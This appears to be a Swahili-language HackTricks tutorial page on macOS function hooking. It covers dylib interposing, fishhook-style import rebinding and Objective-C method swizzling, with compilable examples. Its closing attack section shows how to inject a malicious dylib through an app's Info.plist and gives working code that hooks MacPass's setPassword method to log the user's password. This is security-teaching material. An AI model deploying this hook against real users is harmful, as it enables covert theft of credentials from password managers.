# <span class="translation-source-anchor" id="macos-function-hooking"></span>Uingiliaji wa Hook wa Kazi za macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>Uingizaji wa Kati wa Kazi

Unda **dylib** yenye sehemu ya **`__interpose` (`__DATA___interpose`)** (au sehemu iliyoalamishwa kwa **`S_INTERPOSING`**) yenye jozi za **viashiria vya kazi** vinavyoelekeza kwenye kazi **asili** na **mbadala** .

Kisha, **ingiza** dylib kwa kutumia **`DYLD_INSERT_LIBRARIES`** (uingiliaji wa kati lazima ufanyike kabla programu kuu haijapakiwa). Ni wazi kwamba [**vizuizi** vinavyotumika kwa matumizi ya **`DYLD_INSERT_LIBRARIES`** vinatumika pia hapa](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>Uingiliaji wa printf

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> Kigezo cha mazingira **`DYLD_PRINT_INTERPOSING`** kinaweza kutumika kutatua hitilafu za uingizaji wa kati na kitachapisha mchakato wa uingizaji wa kati.

Pia kumbuka kuwa **uingiliaji wa kati hutokea kati ya mchakato na maktaba zilizopakiwa**; haufanyi kazi na akiba ya maktaba zinazoshirikiwa.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>Uingizaji wa Kati Unaobadilika

Sasa inawezekana pia kuingilia kati kazi wakati wa utekelezaji kwa kutumia kazi ya **`dyld_dynamic_interpose`**. Hii huruhusu kuingilia kati kazi **kikamilifu kupitia msimbo** wakati wa **utekelezaji** , badala ya kufanya hivyo tu **mwanzoni**.

Unahitaji tu kubainisha **jozi** za **kazi itakayobadilishwa na kazi mbadala** .

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>Ufungamanishaji Upya wa Jedwali la Uingizaji (mtindo wa fishhook)

Ikiwa tayari una uwezo wa kutekeleza msimbo **ndani ya mchakato** na unataka kuingilia **kazi ya C iliyoingizwa** bila kuwasha upya lengwa, mbinu ya kawaida sana ni **ufungamanishaji upya wa alama** (iliyoenezwa na **`fishhook`**).

Badala ya kutumia sehemu ya **`__interpose`** , mbinu hii hupitia metadata ya Mach-O (`__LINKEDIT` -> jedwali la alama zisizo za moja kwa moja -> `__la_symbol_ptr` / `__nl_symbol_ptr`) na **hubatilisha nafasi ya uingizaji** inayotumiwa na picha ya sasa. Hii ni muhimu sana kwa kuingilia kazi katika mchakato **ambao tayari unaendeshwa** , au kwa kuingilia **picha moja tu** kwa kutumia **`rebind_symbols_image`**.<sup>[[2]](#references)</sup>

> [!TIP]
> Hii huathiri tu miito inayopita kwa kweli kwenye **kiashiria cha uingizaji**. Ikiwa kazi lengwa **inaitwa moja kwa moja ndani ya picha hiyo hiyo**, hakuna nafasi ya uingizaji ya kuandika upya, kwa hiyo mbinu hii haitaona eneo hilo la mwito.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

Katika matoleo mapya ya macOS, malengo mengi ya ufungamanishaji upya hayapo tena kwenye kurasa za **`__DATA`** zinazoweza kuandikwa. Kwa kawaida, zana za kufungamanisha upya huhitaji kufanya **`__DATA_CONST`** iweze kuandikwa kwa muda kabla ya kurekebisha kiashiria. Zaidi ya hayo, kwenye Apple Silicon / **`arm64e`** , tarajia viashiria vilivyothibitishwa na uelekezaji wa ziada katika **`__AUTH_CONST.__auth_got`**; kwa hiyo, zana ya kufungamanisha upya inayochanganua tu sehemu za kawaida za viashiria vya alama za upakiaji wa kuchelewa/usio wa kuchelewa inaweza kukosa baadhi ya maeneo ya miito.<sup>[[3]](#references)</sup>

> [!CAUTION]
> ABI ya **`arm64e`** hutumia **Uthibitishaji wa Viashiria (PAC)** kwa viashiria vingi vya kazi. Uandishi wa viashiria bila uthibitishaji, ambao ulikuwa ukifanya kazi kwenye Intel, unaweza kuvunja eneo la mwito kwenye Apple Silicon. Unapoandika zana yako ya kufungamanisha upya au ya kuingilia kati ndani ya msimbo, uwe tayari kutumia visaidizi vya **`<ptrauth.h>`** kama vile **`ptrauth_sign_unauthenticated`** au **`ptrauth_auth_and_resign`** , na ufanye majaribio mahususi kwenye malengo ya **`arm64e`** .

Kwa maelezo zaidi kuhusu **`__AUTH`**, **`__AUTH_CONST`** na **`__auth_got`**, angalia [ukurasa huu](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md).

## <span class="translation-source-anchor" id="method-swizzling"></span>Kubadilishana kwa Mbinu

Katika ObjectiveC, hivi ndivyo mbinu inavyoitwa: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

Inahitajika **objekti**, **mbinu** na **vigezo**. Na mbinu inapoitwa, **ujumbe hutumwa** kwa kutumia chaguo la kukokotoa **`objc_msgSend`**: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

Objekti ni **`someObject`**, mbinu ni **`@selector(method1p1:p2:)`** na hoja ni **value1**, **value2**.

Kwa kufuata miundo ya objekti, inawezekana kufikia **mkusanyiko wa mbinu** ambamo **majina** na **viashiria** vya msimbo wa mbinu **vimehifadhiwa**.<sup>[[1]](#references)</sup>

> [!CAUTION]
> Kumbuka kuwa kwa sababu mbinu na madarasa hufikiwa kwa kutumia majina yake, taarifa hii huhifadhiwa kwenye faili ya binary, kwa hivyo inawezekana kuipata kwa kutumia `otool -ov </path/bin>` au [`class-dump </path/bin>`](https://github.com/nygard/class-dump)

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>Kufikia mbinu ghafi

Inawezekana kufikia taarifa za mbinu, kama vile jina, idadi ya vigezo au anwani, kama inavyoonyeshwa kwenye mfano ufuatao:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>Kubadilishana kwa Mbinu kwa kutumia method_exchangeImplementations

Chaguo la kukokotoa **`method_exchangeImplementations`** huruhusu **kubadilisha** **anwani** ya **utekelezaji** wa **chaguo moja la kukokotoa na jingine**.

> [!CAUTION]
> Kwa hiyo, chaguo la kukokotoa linapoitwa, **linalotekelezwa ni lile jingine**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> Katika hali hii, ikiwa **msimbo wa utekelezaji wa** mbinu **halali** **unakagua** **jina** la mbinu, unaweza **kubaini** ubadilishanaji huu wa mbinu na kuuzuia usifanye kazi.
>
> Mbinu ifuatayo haina kizuizi hiki.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>Kubadilishana kwa Mbinu kwa kutumia method_setImplementation

Muundo uliotangulia si wa kawaida kwa sababu unabadilisha utekelezaji wa mbinu mbili, kila moja kwa utekelezaji wa nyingine. Kwa kutumia chaguo la kukokotoa **`method_setImplementation`** unaweza **kubadilisha** **utekelezaji** wa **mbinu moja na nyingine**.

Kumbuka tu **kuhifadhi anwani ya utekelezaji wa ile ya awali** ikiwa utaiita kutoka kwenye utekelezaji mpya kabla ya kuibadilisha, kwa sababu baadaye itakuwa vigumu zaidi kupata anwani hiyo.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Mbinu za Mashambulizi ya Hook

Katika ukurasa huu, njia mbalimbali za kuweka hook kwenye chaguo za kukokotoa zimejadiliwa. Hata hivyo, zilihitaji **kuendesha msimbo ndani ya mchakato unaolengwa na shambulio**.

Ili kufanya hivyo, mbinu rahisi zaidi ni kuingiza [Dyld kupitia vigeu vya mazingira au utekaji nyara](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md). Hata hivyo, nadhani hili linaweza pia kufanywa kupitia [uingizaji wa Dylib kwenye mchakato](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port).

Hata hivyo, chaguo zote mbili **zina kikomo** kwa faili za jozi/michakato **isiyolindwa** . Chunguza kila mbinu ili ujifunze zaidi kuhusu vikwazo vyake.

Hata hivyo, shambulio la kunasa kazi ni mahususi sana; mshambulizi atafanya hivi ili **kuiba taarifa nyeti kutoka ndani ya mchakato** (vinginevyo ungefanya tu shambulio la kuingiza msimbo kwenye mchakato). Na taarifa hizi nyeti zinaweza kuwa katika programu zilizopakuliwa na mtumiaji, kama vile MacPass.

Kwa hiyo, njia ya mshambulizi itakuwa kutafuta udhaifu au kuondoa sahihi ya programu, kisha kuingiza kigeu cha mazingira **`DYLD_INSERT_LIBRARIES`** kupitia Info.plist ya programu, na kuongeza kitu kama hiki:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

kisha **kusajili upya** programu:

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

Ongeza msimbo wa kunasa kazi kwenye maktaba hiyo ili kutoa taarifa kwa siri: manenosiri, ujumbe...

> [!CAUTION]
> Kumbuka kwamba katika matoleo mapya zaidi ya macOS, ukiondoa **sahihi** ya faili ya jozi ya programu na ilikuwa imeshaendeshwa awali, macOS **haitaendesha tena programu hiyo** .

#### <span class="translation-source-anchor" id="library-example"></span>Mfano wa maktaba

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kubadilishana kwa Mbinu - NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: Maktaba inayorahisisha mchakato wa kufunga upya alama kwa njia ya nguvu katika faili za jozi za Mach-O](https://github.com/facebook/fishhook)
- [3] [Uthibitishaji wa Vielekezi — Hati za Clang](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


